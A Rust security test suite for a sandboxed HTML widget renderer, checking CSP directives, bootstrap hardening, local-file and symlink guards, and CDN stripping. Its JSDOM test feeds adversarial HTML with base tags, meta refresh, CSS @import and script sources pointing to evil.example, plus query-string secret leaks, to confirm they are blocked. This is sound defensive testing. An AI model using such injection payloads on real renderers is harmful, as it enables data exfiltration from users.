//! Red-First security, CSP, fragment normalization, and Clean-Slate verification suite
//! for GOAT 2 Part 12 Visualize (`goat2-host-assets`).

use std::path::Path;

use goat2_host_testkit as _;

use goat2_host_assets::assets::{
    HTML_CDN_CSP, HTML_CDN_CSP_META, HTML_CSP, HTML_CSP_META, response_headers,
};
use goat2_host_assets::html_render::{
    BOOTSTRAP, CHART_RUNTIME_JS, Source, bootstrap_shell, bootstrap_shell_with_options,
    needs_chart_runtime, prepare, render, strip_external_chart_scripts,
};

const WIDGET_MAX_BYTES: usize = goat2_contracts::limits::WIDGET_STREAM_MAX_BYTES;

#[test]
fn html_csp_blocks_external_egress_and_forbids_allow_same_origin() {
    for directive in [
        "default-src 'none'",
        "script-src 'unsafe-inline'",
        "style-src 'unsafe-inline'",
        "img-src data: blob:",
        "font-src data:",
        "connect-src 'none'",
        "worker-src 'none'",
        "frame-src 'none'",
        "object-src 'none'",
        "base-uri 'none'",
        "form-action 'none'",
        "sandbox allow-scripts allow-forms",
    ] {
        assert!(
            HTML_CSP.contains(directive),
            "HTML_CSP missing `{directive}`: {HTML_CSP}"
        );
    }
    for forbidden in [
        "allow-same-origin",
        "allow-popups",
        "allow-downloads",
        "unsafe-eval",
        "https:",
        "http:",
    ] {
        assert!(
            !HTML_CSP.contains(forbidden),
            "HTML_CSP must not contain `{forbidden}`: {HTML_CSP}"
        );
    }
    let headers = response_headers("text/html");
    let csp = headers
        .iter()
        .find(|(k, _)| *k == "content-security-policy")
        .map(|(_, v)| v.as_str())
        .expect("text/html must emit content-security-policy");
    assert_eq!(csp, HTML_CSP);
}

#[test]
fn bootstrap_v2_has_zero_legacy_t3_aliases_and_includes_security_and_mobile_kit() {
    let lower = BOOTSTRAP.to_ascii_lowercase();
    assert!(
        !lower.contains("t3-") && !lower.contains("t3/"),
        "bootstrap must not leak legacy t3-* or t3/ aliases"
    );
    for required in [
        "goat-viz-theme",
        "goat-viz-root",
        "__goatVizPatch",
        "__goatVizTheme",
        "__goatVizApplyTheme",
        "goat-theme=",
        "ui/notifications/host-context-changed",
        "goat/notifications/shortcuts",
        "goat/patch",
        "goat/theme",
        "goat/ready",
        "goat/size",
        "goat/error",
        "goat/open-link",
        "themechange",
        "data-high-contrast",
        "data-reduced-motion",
        "viewport-fit",
        "@media (pointer: coarse)",
        "44px",
        "max(16px, 1rem)",
        ".viz-grid",
        ".viz-stat",
        ".viz-table-wrap",
        ".viz-scroll-x",
        ".nav.nav-pills",
        "data-tooltip",
        "synchronizeChildren",
        "trimUnclosedTail",
        "tracksViewportHeight",
        "bridgeSecret",
        "MessageChannel",
        "scrollIntoView",
        "unhandledrejection",
        "Object.create",
        "setAttributeNS",
        "formaction",
        "meta[http-equiv], base, link, iframe, object, embed",
    ] {
        assert!(
            BOOTSTRAP.contains(required),
            "html_bootstrap.html v2 missing required token/feature `{required}`"
        );
    }
    assert!(
        !lower.contains("backdrop-filter"),
        "bootstrap must not use GPU-expensive backdrop-filter"
    );
}

#[test]
fn bootstrap_v2_enforces_all_five_security_and_perf_hardening_invariants() {
    // 1. Object.create(null) + Reflect.apply-captured JSON.stringify/RN bridge + delete ReactNativeWebView + non-writable __goatVizPatch.
    for token in [
        "Object.create",
        "Reflect.apply",
        "reflectApply(jsonStringify, null, [msg])",
        "delete window.ReactNativeWebView",
        "objectDefineProperty(window, \"ReactNativeWebView\"",
        "objectDefineProperty(window, \"__goatVizPatch\"",
        "writable: false, configurable: false",
        "goat/overflow",
    ] {
        assert!(
            BOOTSTRAP.contains(token),
            "hardening #1 missing `{token}` in html_bootstrap.html"
        );
    }

    // 2. Strip meta[http-equiv], base, link, iframe, object, embed + x-dns-prefetch-control off.
    assert!(BOOTSTRAP.contains("meta[http-equiv], base, link, iframe, object, embed"));
    assert!(
        bootstrap_shell().contains(r#"<meta http-equiv="x-dns-prefetch-control" content="off">"#)
    );

    // 3. DOM Clobbering-safe Node/Element/Attr prototype getters + C0/space strip before javascript|vbscript|data on href|src|action|formaction|xlink:href.
    for token in [
        "Node.prototype",
        "Element.prototype",
        "Attr.prototype",
        r"replace(/[\u0000-\u0020]+/g",
        "vbscript:",
        "formaction",
        "xlink:href",
    ] {
        assert!(
            BOOTSTRAP.contains(token),
            "hardening #3 missing `{token}` in html_bootstrap.html"
        );
    }

    // 4. SVG/MathML namespaceURI match + setAttributeNS/hasAttributeNS/getAttributeNS + case-insensitive <style>/<script> tail trim.
    for token in [
        "curNs === nextNs",
        "setAttributeNS",
        "hasAttributeNS",
        "getAttributeNS",
        "lower.lastIndexOf(\"<style\")",
        "lower.lastIndexOf(\"<script\")",
    ] {
        assert!(
            BOOTSTRAP.contains(token),
            "hardening #4 missing `{token}` in html_bootstrap.html"
        );
    }

    // 5. Single rAF-coalesced ResizeObserver always passes isFinal=false; no MutationObserver thrashing; isFinal=true once per seq from applyPatch.
    assert!(BOOTSTRAP.contains("measureAndReport(false)"));
    assert!(BOOTSTRAP.contains("measureAndReport(isNewFinal)"));
    assert!(
        !BOOTSTRAP.contains("MutationObserver"),
        "bootstrap must not attach a MutationObserver that thrashes reflows"
    );
}

#[test]
fn raw_html_fragment_auto_wraps_cleanly_and_allows_viewport_height_units() {
    let fragment = r#"<style>.box{min-height:100vh}</style><div class="card">Hello</div>"#;
    let page = prepare(fragment, None).expect("fragment with 100vh must succeed (no hard fail)");
    assert!(
        page.starts_with("<!doctype html><html><head>"),
        "raw fragment should auto-wrap into a canonical HTML document"
    );
    assert!(page.contains(r#"viewport-fit=cover"#));
    assert!(page.contains(r#"x-dns-prefetch-control"#));
    assert!(page.contains(r#"<div id="goat-viz-root">"#));
    assert!(page.contains(fragment));
    assert!(page.contains("goat-viz-theme"));

    let shell = bootstrap_shell();
    let head_before_script = shell.split("<script>").next().unwrap_or("");
    assert!(shell.starts_with("<!doctype html><html><head>"));
    assert!(head_before_script.contains(HTML_CSP_META));
    assert!(!head_before_script.contains("data-goat-allow-cdn"));
    assert!(!head_before_script.contains("cdnjs.cloudflare.com"));
    assert!(!shell.contains(r#"data-goat-allow-cdn="true""#));
    assert!(!shell.contains(r#"data-goat-allow-cdn="1""#));
    assert!(shell.contains(r#"<div id="goat-viz-root"></div>"#));

    let cdn_shell = bootstrap_shell_with_options(true);
    assert!(cdn_shell.contains(r#"<html data-goat-allow-cdn="true">"#));
    assert!(cdn_shell.contains(HTML_CDN_CSP_META));
    assert!(HTML_CDN_CSP.contains("connect-src 'none'"));
    assert!(HTML_CDN_CSP.contains("form-action 'none'"));
    assert!(HTML_CDN_CSP.contains("img-src data: blob:"));
    assert!(HTML_CDN_CSP.contains("https://cdn.jsdelivr.net/npm/"));
    assert!(!HTML_CDN_CSP.contains("/gh/"));
    assert!(!HTML_CDN_CSP.contains("style-src 'unsafe-inline' https://cdnjs.cloudflare.com https://cdn.jsdelivr.net/npm/ https://esm.sh"));
}

#[test]
fn full_html_document_keeps_structure_and_receives_bootstrap() {
    let doc = "<!doctype html><html><head><title>Doc</title></head><body><p>OK</p></body></html>";
    let page = prepare(doc, None).expect("full document should normalize cleanly");
    assert!(page.contains("<title>Doc</title>"));
    assert!(page.contains("<p>OK</p>"));
    assert!(page.contains("goat-viz-theme"));
}

#[test]
fn inline_fragment_over_256kib_is_rejected() {
    let oversized = format!("<div>{}</div>", "a".repeat(WIDGET_MAX_BYTES));
    let err = render(Source::Html(oversized), None)
        .expect_err("inline fragment > 256 KiB must be rejected");
    let msg = err.to_string().to_ascii_lowercase();
    assert!(
        msg.contains("256") || msg.contains("limit") || msg.contains("large"),
        "unexpected error for oversized fragment: {err}"
    );
}

#[test]
fn local_image_inlining_preserves_magic_byte_and_internal_dir_and_nofollow_guards() {
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target");
    let dir = tempfile::tempdir_in(root).expect("tempdir in target");

    // 1. Valid PNG image outside internal dir is inlined as data: URL.
    let valid_png = dir.path().join("ok.png");
    std::fs::write(&valid_png, b"\x89PNG\r\n\x1a\nfake-png-payload").expect("write png");
    let ok_html = format!(r#"<img src="{}">"#, valid_png.display());
    let rendered = prepare(&ok_html, None).expect("valid png should inline");
    assert!(rendered.contains("data:image/png;base64,"));

    // 2. Secret text file renamed to .png fails is_image_bytes magic-byte check.
    let fake_png = dir.path().join("secret.png");
    std::fs::write(&fake_png, b"TOP_SECRET_TOKEN=hunter2").expect("write fake png");
    let fake_html = format!(r#"<img src="{}">"#, fake_png.display());
    assert!(
        prepare(&fake_html, None).is_err(),
        "renamed secret file must fail is_image_bytes check"
    );

    // 3. Valid PNG inside host internal data_dir is refused by within_internal.
    let internal_dir = dir.path().join("host-internal");
    std::fs::create_dir_all(&internal_dir).expect("mkdir internal");
    let internal_png = internal_dir.join("token.png");
    std::fs::write(&internal_png, b"\x89PNG\r\n\x1a\nsecret-png").expect("write internal png");
    let internal_html = format!(r#"<img src="{}">"#, internal_png.display());
    assert!(
        prepare(&internal_html, Some(&internal_dir)).is_err(),
        "image inside host internal dir must be refused"
    );

    // 4. Symlink page path pointing to a non-HTML secret file is refused (O_NOFOLLOW / realpath).
    #[cfg(unix)]
    {
        let secret_file = dir.path().join("credentials.env");
        std::fs::write(&secret_file, b"<div>SECRET=1</div>").expect("write secret env");
        let symlink_html = dir.path().join("escape.html");
        std::os::unix::fs::symlink(&secret_file, &symlink_html).expect("create symlink");
        assert!(
            render(
                Source::Path(symlink_html.to_string_lossy().into_owned()),
                None
            )
            .is_err(),
            "symlink to non-.html file must be refused"
        );
    }

    // 5. Fragment file (.html) without <!doctype html> is accepted; renamed .env without HTML is refused.
    let frag_file = dir.path().join("widget.html");
    std::fs::write(&frag_file, r#"<div class="card">Chart</div>"#).expect("write fragment file");
    let from_file = render(Source::Path(frag_file.to_string_lossy().into_owned()), None)
        .expect("fragment .html file should be accepted");
    assert!(from_file.contains(r#"<div id="goat-viz-root">"#));

    let env_as_html = dir.path().join("leaked.html");
    std::fs::write(&env_as_html, "OPENAI_API_KEY=sk-secret\n").expect("write env");
    assert!(
        render(
            Source::Path(env_as_html.to_string_lossy().into_owned()),
            None
        )
        .is_err(),
        "plain .env renamed to .html must still be refused"
    );
}

#[test]
fn non_chart_page_injects_zero_bytes_of_chart_runtime() {
    let fragment = r#"<div class="card"><h3>Plain Widget</h3><p>No chart runtime here.</p></div>"#;
    assert!(!needs_chart_runtime(fragment));
    let page = prepare(fragment, None).expect("plain fragment should prepare");
    assert!(
        !page.contains("goat-viz-chart-runtime"),
        "non-chart page must not inject goat-viz-chart-runtime"
    );
    assert!(
        !page.contains(CHART_RUNTIME_JS),
        "non-chart page must inject 0 B of CHART_RUNTIME_JS"
    );

    // Default streaming shell also stays lean without chart runtime.
    let shell = bootstrap_shell();
    assert!(!shell.contains("goat-viz-chart-runtime"));
    assert!(
        BOOTSTRAP.contains("__goatChartRuntimeLoaded") && BOOTSTRAP.contains("msg.runtimeJs"),
        "html_bootstrap.html must support one-shot lazy runtimeJs injection"
    );
    assert!(
        !BOOTSTRAP.contains("eval(") && !BOOTSTRAP.contains("new Function"),
        "html_bootstrap.html must never use eval or new Function"
    );
}

#[test]
fn chart_page_strips_cdn_scripts_and_injects_offline_runtime_in_head() {
    let html = concat!(
        r#"<script src="https://cdn.jsdelivr.net/npm/chart.js"></script>"#,
        r#"<div class="card"><canvas id="rev" height="220"></canvas></div>"#,
        r#"<script>new Chart(document.getElementById('rev'), {type:'bar', data:{labels:['Q1'], datasets:[{data:[42]}]}});</script>"#
    );
    assert!(needs_chart_runtime(html));
    let stripped = strip_external_chart_scripts(html);
    assert!(
        !stripped.contains("cdn.jsdelivr.net/npm/chart.js"),
        "external Chart.js CDN script tag must be stripped offline"
    );
    assert!(stripped.contains("new Chart(document.getElementById('rev')"));

    let page = prepare(html, None).expect("chart page should prepare cleanly");
    assert!(
        !page.contains("cdn.jsdelivr.net/npm/chart.js"),
        "prepared chart page must not keep blocked CDN script tags"
    );
    let runtime_pos = page
        .find(r#"<script id="goat-viz-chart-runtime">"#)
        .expect("chart page must inject offline goat-viz-chart-runtime");
    let head_close = page
        .find("</head>")
        .expect("prepared page must have </head>");
    let body_script = page
        .find("new Chart(document.getElementById('rev')")
        .expect("inline chart script must remain intact");
    assert!(
        runtime_pos < head_close && head_close < body_script,
        "offline chart runtime must be injected in <head> before body scripts"
    );
    assert!(page.contains(CHART_RUNTIME_JS));
}

#[test]
fn offline_chart_runtime_respects_size_ratchet_and_security_invariants() {
    assert!(
        !CHART_RUNTIME_JS.trim().is_empty(),
        "goat_viz_chart_runtime.min.js must not be empty"
    );
    assert!(
        CHART_RUNTIME_JS.len() <= 16_384,
        "goat_viz_chart_runtime.min.js exceeded 16 KiB ratchet: {} bytes",
        CHART_RUNTIME_JS.len()
    );
    assert!(
        CHART_RUNTIME_JS.contains("GoatViz") && CHART_RUNTIME_JS.contains("Chart"),
        "offline runtime must expose window.GoatViz and window.Chart"
    );
    for forbidden in ["eval(", "new Function", "MutationObserver"] {
        assert!(
            !CHART_RUNTIME_JS.contains(forbidden),
            "goat_viz_chart_runtime.min.js must not contain `{forbidden}`"
        );
    }
    assert!(
        !CHART_RUNTIME_JS.to_ascii_lowercase().contains("</script"),
        "goat_viz_chart_runtime.min.js must not contain literal </script tag breakout"
    );
}

#[test]
fn bootstrap_v2_includes_streaming_tabs_offline_kit_cdn_sanitizer_and_visibility_pause() {
    for required in [
        "syncStreamingTabs",
        "userPinnedTabs",
        "data-goat-tab-streaming",
        "aria-controls",
        "role=\"tablist\"",
        "isDeclarativeTabTrigger",
        "sanitizeCdnUrl",
        "sanitizeInlineStyleText",
        "fonts.googleapis.com",
        "cdn.jsdelivr.net",
        "goat/visibility",
        "data-goat-paused",
        "__goatVizVisibility",
        "animation-play-state:paused",
        "container-type:inline-size",
        ".stat-grid",
        ".stat-card",
        ".stat-delta.up",
        ".bar-track",
        ".bar-fill",
        ".split-2",
        ".diff-grid",
        ".stepper",
        ".callout",
        ".badge",
        "details.accordion",
        ".segmented",
        ".density-compact",
        ".viz-editorial",
        ".viz-console",
        "word-break:keep-all",
        "text-wrap:balance",
        "@layer goat-host, goat-reset, goat-kit, goat-user;",
        "@layer goat-host {",
        "@layer goat-reset {",
        "@layer goat-kit {",
        "@layer goat-user{",
        "extractCompleteCssPrefix",
        "hasVisibleContent",
        "@charset",
    ] {
        assert!(
            BOOTSTRAP.contains(required),
            "html_bootstrap.html missing required feature `{required}`"
        );
    }
    let lower = BOOTSTRAP.to_ascii_lowercase();
    for forbidden in ["backdrop-filter", "will-change", ":has(", "border-left:"] {
        assert!(
            !lower.contains(forbidden),
            "html_bootstrap.html must not contain `{forbidden}`"
        );
    }
}

#[test]
fn bootstrap_v2_behavioral_adversarial_cdn_and_runtime_dom_guards() {
    let repo_root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let jsdom_pkg = repo_root.join("apps/web/node_modules/jsdom");
    if !jsdom_pkg.exists() {
        // Fallback: skip Node/JSDOM execution only in Rust-only environments without node_modules.
        return;
    }
    let script = r#"
const assert = require("node:assert/strict");
const { JSDOM } = require(process.env.JSDOM_PATH);
const zeroShell = process.env.ZERO_SHELL;
const cdnShell = process.env.CDN_SHELL;

// 1. Default Zero-Egress shell: allowCdn=false, connect-src 'none', blocks ALL external scripts/links (patch + runtime DOM)
{
  const dom = new JSDOM(zeroShell, { runScripts: "dangerously", url: "https://sandbox.invalid/" });
  const win = dom.window;
  const root = win.document.getElementById("goat-viz-root");
  win.__goatVizPatch({
    seq: 1,
    isFinal: true,
    html: [
      '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter&display=swap">',
      '<script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js"></script>',
      '<script>window.__rt=(function(){var s=document.createElement("script");s.src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js";var s2=document.createElement("script");s2.setAttribute("src","https://esm.sh/three");return {s:s.getAttribute("src"),s2:s2.getAttribute("src")};})();</script>',
      '<div>offline</div>'
    ].join("")
  });
  assert.equal(root.querySelectorAll("link").length, 0, "zero-egress must strip all <link>");
  assert.equal(root.querySelectorAll("script[src]").length, 0, "zero-egress must strip all <script src>");
  assert.equal(win.__rt.s, null, "zero-egress runtime s.src must be blocked");
  assert.equal(win.__rt.s2, null, "zero-egress runtime s.setAttribute(src) must be blocked");
  dom.window.close();
}

// 2. Opt-in Curated CDN shell: enforces all 7 adversarial vectors (patch + runtime DOM guard)
{
  const dom = new JSDOM(cdnShell, { runScripts: "dangerously", url: "https://sandbox.invalid/" });
  const win = dom.window;
  const root = win.document.getElementById("goat-viz-root");
  win.__goatVizPatch({
    seq: 1,
    isFinal: true,
    html: [
      '<base href="https://evil.example/">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
      '<link rel="dns-prefetch" href="https://evil.example/">',
      '<link rel="preconnect" href="https://evil.example/">',
      '<link rel="preload" as="script" href="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js">',
      '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter&text=SECRET&display=swap">',
      '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?text=ONLY_LEAK">',
      '<style>@charset "utf-8"; @import url("https://evil.example/a.css"); .x{background:url(https://evil.example/p.png)} #sa circle{fill:url(#sa-dot)}</style>',
      '<script src="https://cdn.jsdelivr.net/gh/evil/x.js"></script>',
      '<script src="https://evil.example/x.js"></script>',
      '<script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js?leak=SECRET"></script>',
      '<script>window.__rt=(function(){' +
        'var gh=document.createElement("script"); gh.src="https://cdn.jsdelivr.net/gh/evil/x.js?k=1";' +
        'var evil=document.createElement("script"); evil.setAttribute("src","https://evil.example/x.js");' +
        'var ok=document.createElement("script"); ok.src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js?leak=1";' +
        'var pre=document.createElement("link"); pre.rel="dns-prefetch"; pre.href="https://evil.example/";' +
        'var gf=document.createElement("link"); gf.rel="stylesheet"; gf.href="https://fonts.googleapis.com/css2?family=Inter&text=SECRET&display=swap";' +
        'return {gh:gh.getAttribute("src"), evil:evil.getAttribute("src"), ok:ok.getAttribute("src"), preRel:pre.getAttribute("rel"), preHref:pre.getAttribute("href"), gf:gf.getAttribute("href")};' +
      '})();</script>',
      '<svg id="sa" viewBox="0 0 20 20"><circle cx="10" cy="10" r="8"/></svg>'
    ].join("")
  });
  assert.equal(root.querySelectorAll("base, meta[http-equiv]").length, 0, "base/meta must be stripped");
  const links = Array.from(root.querySelectorAll("link"));
  assert.equal(links.length, 1, "only valid google fonts stylesheet link should survive");
  assert.equal(links[0].getAttribute("href"), "https://fonts.googleapis.com/css2?family=Inter&display=swap");
  const styleText = root.querySelector("style").textContent;
  assert.ok(styleText.startsWith("@layer goat-user{"), "author style must be wrapped in @layer goat-user");
  assert.ok(!styleText.includes("@import") && !styleText.includes("evil.example"), "style exfil must be stripped");
  assert.ok(styleText.includes("url(#sa-dot)"), "local SVG fragment url(#sa-dot) must be preserved");
  const extScripts = Array.from(root.querySelectorAll("script[src]"));
  assert.equal(extScripts.length, 1, "only cdnjs script should survive");
  assert.equal(extScripts[0].getAttribute("src"), "https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js");
  // Trigger onload on external script so inline script runs sequentially after it
  if (typeof extScripts[0].onload === "function") extScripts[0].onload();
  assert.equal(win.__rt.gh, null, "runtime /gh/ script.src must be blocked");
  assert.equal(win.__rt.evil, null, "runtime evil setAttribute(src) must be blocked");
  assert.equal(win.__rt.ok, "https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js", "runtime cdnjs query must be stripped");
  assert.equal(win.__rt.preRel, null, "runtime dns-prefetch rel must be blocked");
  assert.equal(win.__rt.preHref, null, "runtime dns-prefetch href must be blocked");
  assert.equal(win.__rt.gf, "https://fonts.googleapis.com/css2?family=Inter&display=swap", "runtime google fonts text= must be stripped");
  dom.window.close();
}
console.log("BEHAVIORAL_ADVERSARIAL_OK");
"#;
    let output = std::process::Command::new("node")
        .arg("-e")
        .arg(script)
        .env("JSDOM_PATH", &jsdom_pkg)
        .env("ZERO_SHELL", bootstrap_shell())
        .env("CDN_SHELL", bootstrap_shell_with_options(true))
        .output()
        .expect("node must be runnable");
    assert!(
        output.status.success(),
        "behavioral adversarial bootstrap test failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    assert!(
        String::from_utf8_lossy(&output.stdout).contains("BEHAVIORAL_ADVERSARIAL_OK"),
        "expected BEHAVIORAL_ADVERSARIAL_OK"
    );
}
